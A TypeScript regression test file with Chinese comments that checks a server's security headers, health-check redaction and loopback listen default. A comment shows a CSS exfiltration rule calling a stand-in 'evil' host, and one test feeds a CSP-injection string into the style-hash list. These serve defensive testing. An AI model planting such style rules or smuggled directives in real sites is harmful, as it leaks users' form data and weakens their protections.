/**
 * 安全响应头 / 健康检查暴露面 / 监听地址的纯函数回归。
 *
 * 为什么必须常驻：
 *  ① 安全头是**只在浏览器里生效**的配置，服务端看日志、curl 看 200 都发现不了它没发出去。
 *     曾经 `Permissions-Policy` 一直缺失而没人察觉 —— 因为没有任何一处代码在报错。
 *  ② `/api/health` 曾经把 version / uptimeSec / sessions / rssMb 一并吐给匿名访客，
 *     等于给扫描器免费提供「这版有没有已知漏洞 / 会话表有多少行 / 进程占多少内存」。
 *     这类"信息量不大但刚好够用"的泄露，靠人眼 review 极易被当成正常运维字段放过。
 *  ③ 监听地址默认值决定了 3001 是只对本机 nginx 开门，还是对整个内网/公网开门。
 *     这个默认值一旦被改回 0.0.0.0，**边界就只剩云安全组一层**，而安全组往往没人复核。
 */
import { buildSecurityHeaders, publicHealthPayload, resolveListenHost } from '../../server/src/securityHeaders.js'

let pass = 0
let fail = 0
function check(name: string, cond: boolean, detail = '') {
  if (cond) {
    pass++
    console.log(`  ✅ ${name}`)
  } else {
    fail++
    console.log(`  ❌ ${name}${detail ? `  → ${detail}` : ''}`)
  }
}

const HASH = 'sha256-mVnbNvLALIjC3F1oengEJzMJuojpyJJlToSVBUErwH0='

console.log('\n【1】CSP：内联 theme-init 的 sha256 必须按需放行')
{
  const withHash = buildSecurityHeaders(HASH)
  check('有 hash 时 script-src 带 sha256', withHash['Content-Security-Policy'].includes(`'${HASH}'`), withHash['Content-Security-Policy'])
  check('script-src 不含 unsafe-inline', !withHash['Content-Security-Policy'].includes("script-src 'self' 'unsafe-inline'"))
  const noHash = buildSecurityHeaders(null)
  check('无 hash 时只有 self', /script-src 'self'(;|$)/.test(noHash['Content-Security-Policy']), noHash['Content-Security-Policy'])
  check('object-src none 仍在', noHash['Content-Security-Policy'].includes("object-src 'none'"))
  check('frame-ancestors self 仍在', noHash['Content-Security-Policy'].includes("frame-ancestors 'self'"))
}

console.log('\n【2】既有安全头不得被这次重构弄丢')
{
  const h = buildSecurityHeaders(HASH)
  check('X-Content-Type-Options: nosniff', h['X-Content-Type-Options'] === 'nosniff')
  check('Referrer-Policy 仍是 strict-origin-when-cross-origin', h['Referrer-Policy'] === 'strict-origin-when-cross-origin')
  check('X-Frame-Options: SAMEORIGIN', h['X-Frame-Options'] === 'SAMEORIGIN')
  check('X-Permitted-Cross-Domain-Policies: none', h['X-Permitted-Cross-Domain-Policies'] === 'none')
  check('不下发 HSTS（交给 nginx，避免 HTTP 响应里白发一趟）', h['Strict-Transport-Security'] === undefined)
}

console.log('\n【3】新增 Permissions-Policy：默认关掉用不到的强能力')
{
  const pp = buildSecurityHeaders(HASH)['Permissions-Policy'] ?? ''
  check('Permissions-Policy 存在', pp.length > 0)
  /* 相机是唯一"可能要留"的：成绩单/课表拍照走 <input capture>，
     它不受 Permissions-Policy 约束；留 camera=(self) 是为了将来真要 getUserMedia 时不用再改头。 */
  check('camera 只给同源', pp.includes('camera=(self)'), pp)
  for (const feat of ['microphone=()', 'geolocation=()', 'payment=()', 'usb=()', 'serial=()', 'midi=()']) {
    check(`关闭 ${feat}`, pp.includes(feat), pp)
  }
  check('关闭 FLoC/Topics（interest-cohort）', /interest-cohort=\(\)|browsing-topics=\(\)/.test(pp), pp)
  check('关闭 3D 传感器（accelerometer/gyroscope/magnetometer）',
    pp.includes('accelerometer=()') && pp.includes('gyroscope=()') && pp.includes('magnetometer=()'), pp)
}

console.log('\n【4】新增 COOP/CORP：掐断跨窗口引用与跨站子资源')
{
  const h = buildSecurityHeaders(HASH)
  check('Cross-Origin-Opener-Policy: same-origin', h['Cross-Origin-Opener-Policy'] === 'same-origin', String(h['Cross-Origin-Opener-Policy']))
  check('Cross-Origin-Resource-Policy: same-origin', h['Cross-Origin-Resource-Policy'] === 'same-origin', String(h['Cross-Origin-Resource-Policy']))
}

console.log('\n【4b】style-src 收紧（评审 M14）：<style> 只认哈希，style="" 属性仍放行')
{
  /* 场景一：算出了哈希 —— <style> 元素必须被锁死。
     这一条挡的是「纯 CSS 的数据外泄」：
       input[value^="a"] { background: url(//evil/a) }
     逐字符试出表单值，全程不需要执行 JS，XSS 过滤器与 Trusted Types 都拦不到。
     只要 style-src-elem 里没有 'unsafe-inline'，注入的 <style> 就不会生效。 */
  const styleHashes = [
    'sha256-Uc0wnook7MBwaYKTJbldqnPBQ3fNIKXzR+lPfPfoJ1M=',
    'sha256-G6R4gb/Xt7/nJH11MMLsnwf1sIy9U303VqvI0KGAvpk='
  ]
  const tight = buildSecurityHeaders(HASH, styleHashes)['Content-Security-Policy']
  check('有哈希时给出 style-src-elem', /style-src-elem 'self' 'sha256-/.test(tight), tight)
  check('style-src-elem 不含 unsafe-inline（这是 M14 的全部意义）',
    !/style-src-elem[^;]*unsafe-inline/.test(tight), tight)
  check('两个哈希都进了 style-src-elem',
    styleHashes.every((h) => tight.includes(`'${h}'`)), tight)
  /* style="" 属性算不出哈希（属性值不是独立资源），必须靠 style-src-attr 放行。
     不收这一条的话，255 处 style={{}} 与静态 HTML 里的 style="width:..." 全部失效。 */
  check('style-src-attr 保留 unsafe-inline（否则前端内联样式全丢）',
    /style-src-attr 'unsafe-inline'/.test(tight), tight)

  /* 场景二：算不出哈希（构建产物缺失/读取失败）—— 必须回落到老配置。
     宁可少一层防护，也绝不能让线上样式全白。 */
  const fallback = buildSecurityHeaders(HASH)['Content-Security-Policy']
  check('无哈希时回落 style-src unsafe-inline（样式不能丢）',
    /style-src 'self' 'unsafe-inline'/.test(fallback), fallback)
  check('回落时不再出现 style-src-elem（避免半开状态）',
    !fallback.includes('style-src-elem'), fallback)
  /* 空数组与 undefined 走同一条回退路径 */
  check('空数组也走回退',
    /style-src 'self' 'unsafe-inline'/.test(
      buildSecurityHeaders(HASH, [])['Content-Security-Policy']))
  /* 非法哈希（形状不对）必须被过滤掉，不能直接拼进头里 ——
     否则一个带引号/分号的字符串就能改写整条 CSP */
  const dirty = buildSecurityHeaders(HASH, ['sha256-ok=', "'; script-src 'unsafe-inline"])['Content-Security-Policy']
  const elemDirective = /style-src-elem[^;]*/.exec(dirty)?.[0] ?? ''
  check('非法哈希被过滤，style-src-elem 里只剩合法的那一个',
    elemDirective.includes("'sha256-ok='") && !elemDirective.includes('unsafe-inline'), elemDirective)
  check('整体只有一条 script-src（注入没有得逞）',
    dirty.split('script-src').length === 2, dirty)
}

console.log('\n【5】健康检查：匿名访客只该看到"活着没"')
{
  const full = {
    ok: true,
    version: '0.1.0',
    uptimeSec: 31027,
    db: 'ok',
    sessions: 198,
    rssMb: 102,
    mail: { configured: false }
  }
  const anon = publicHealthPayload(full, false)
  check('anon 保留 ok', anon.ok === true)
  check('anon 保留 db', anon.db === 'ok')
  check('anon 保留 mail.configured（部署脚本用它判断邮件是否就绪）',
    (anon.mail as { configured: boolean } | undefined)?.configured === false)
  check('anon 不含 version', anon.version === undefined, JSON.stringify(anon))
  check('anon 不含 uptimeSec', anon.uptimeSec === undefined, JSON.stringify(anon))
  check('anon 不含 sessions', anon.sessions === undefined, JSON.stringify(anon))
  check('anon 不含 rssMb', anon.rssMb === undefined, JSON.stringify(anon))

  const ops = publicHealthPayload(full, true)
  check('detail=1 时运维字段全在',
    ops.version === '0.1.0' && ops.uptimeSec === 31027 && ops.sessions === 198 && ops.rssMb === 102,
    JSON.stringify(ops))

  const degraded = publicHealthPayload({ ...full, ok: false, reason: 'degraded' }, false)
  check('降级原因要保留（探活靠它区分"活着但库坏了"）', degraded.reason === 'degraded')
  check('ok=false 也要保留', degraded.ok === false)
  /* 未降级时不该出现 reason: undefined 这种键，否则 JSON 里会多一个空字段 */
  check('未降级时不出现 reason 键', !('reason' in publicHealthPayload(full, false)))
}

console.log('\n【6】监听地址：默认只开环回')
{
  check('不设 HOST → 127.0.0.1', resolveListenHost(undefined) === '127.0.0.1', String(resolveListenHost(undefined)))
  check('空串 → 127.0.0.1', resolveListenHost('') === '127.0.0.1', String(resolveListenHost('')))
  check('显式 0.0.0.0 才全网', resolveListenHost('0.0.0.0') === '0.0.0.0')
  check('显式 :: → ::（IPv6 全网，用户明确要求才给）', resolveListenHost('::') === '::')
  check('显式 127.0.0.1 原样', resolveListenHost('127.0.0.1') === '127.0.0.1')
  check('IPv6 环回原样', resolveListenHost('::1') === '::1')
  check('奇怪值不静默放行全网（回落到环回）', resolveListenHost('example.com') === '127.0.0.1', String(resolveListenHost('example.com')))
  check('带空格的值先 trim', resolveListenHost('  0.0.0.0  ') === '0.0.0.0', String(resolveListenHost('  0.0.0.0  ')))
}

console.log(`\n──────── 汇总 ────────\n  通过 ${pass} / 失败 ${fail}`)
process.exit(fail === 0 ? 0 : 1)
